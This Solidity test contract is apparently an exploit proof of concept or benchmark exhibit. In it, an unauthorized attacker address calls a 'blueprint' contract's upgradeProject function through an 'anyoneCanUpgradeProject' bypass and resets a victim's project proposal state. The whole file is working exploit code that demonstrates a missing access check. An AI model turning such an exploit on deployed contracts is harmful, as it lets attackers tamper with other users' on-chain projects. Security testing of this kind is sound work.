// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_490_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = bytes32(uint256(0x1234));

        // Victim creates a project and a proposal request (real workflow state).
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "https://server.example");

        (, bytes32 proposalBefore,) = blueprint.getProjectInfo(pid);
        assertTrue(proposalBefore != bytes32(0), "proposal not set");

        // Unauthorized attacker resets the project's proposal/deployment state.
        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, pid);
        bool ok = _bypass("anyoneCanUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 proposalAfter,) = blueprint.getProjectInfo(pid);
        assertEq(proposalAfter, bytes32(0), "proposal not reset");
    }
}
